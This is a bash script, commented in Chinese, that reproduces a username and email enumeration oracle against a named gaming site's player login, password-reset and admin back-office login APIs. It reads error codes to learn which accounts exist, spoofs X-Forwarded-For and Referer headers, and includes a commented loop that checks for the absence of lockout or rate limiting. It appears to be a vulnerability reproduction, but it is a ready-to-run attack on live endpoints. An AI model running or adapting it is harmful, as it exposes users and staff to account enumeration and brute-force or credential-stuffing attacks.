#!/usr/bin/env bash
# havanafortuna 账号存在性 oracle 复现（玩家 + 后台）
# 用法: ./havanafortuna_account_enum_oracle.sh <用户名或邮箱>
# 需先 export REFERER=https://havanafortuna.com/  XFF=73.162.55.55
set -u
CAND="${1:?usage: $0 <username|email>}"
REF="${REFERER:-https://havanafortuna.com/}"
XFFH="${XFF:-73.162.55.55}"
API=https://api.havanafortuna.com
BO=https://bo-api.havanafortuna.com

hdr=(-H 'Content-Type: application/json' -H "Referer: $REF" -H "Origin: ${REF%/}" -H "X-Forwarded-For: $XFFH")

echo "== 1) 玩家登录 oracle（username 位可填用户名或邮箱）"
curl -sk -X POST "$API/api/v1/user/login" "${hdr[@]}" \
  -d "{\"username\":\"$CAND\",\"password\":\"DefinitelyWrong!9\"}" \
  -w '  <-- HTTP %{http_code}\n'
# 400 UserNotExists/3005      -> 不存在
# 400 WrongPasswordError/3120 -> 存在（命中）

echo "== 2) 忘记密码 oracle（邮箱）"
curl -sk -X POST "$API/api/v1/user/forget-password" "${hdr[@]}" \
  -d "{\"email\":\"$CAND\"}" -w '  <-- HTTP %{http_code}\n'
# 404 EMAIL_NOT_EXISTS/3122 -> 未注册
# 200 "Mail has been send..." -> 已注册（真的会发信，别刷）

echo "== 3) 后台管理登录 oracle（枚举管理员/员工邮箱，公网可达未套 CF Access）"
curl -sk -X POST "$BO/api/v1/admin/login" "${hdr[@]}" \
  -d "{\"email\":\"$CAND\",\"password\":\"Zz9!qW8#\"}" -w '  <-- HTTP %{http_code}\n'
# 400 UserNotExists/3005 -> 管理员邮箱不存在；其它错误码/200 -> 存在

# ---- 无失败锁定验证（需一个自建真实账号）----
# for i in 1 2 3 4 5; do
#   curl -sk -X POST "$API/api/v1/user/login" "${hdr[@]}" \
#     -d "{\"username\":\"$REAL_USER\",\"password\":\"Wrong$i!Aa\"}" -w ' HTTP %{http_code} %{time_total}s\n'
#   sleep 2
# done
# 期望：5 次均 400 3120，耗时无阶梯上升、无 429；随后正确口令 -> 200 返回 accessToken
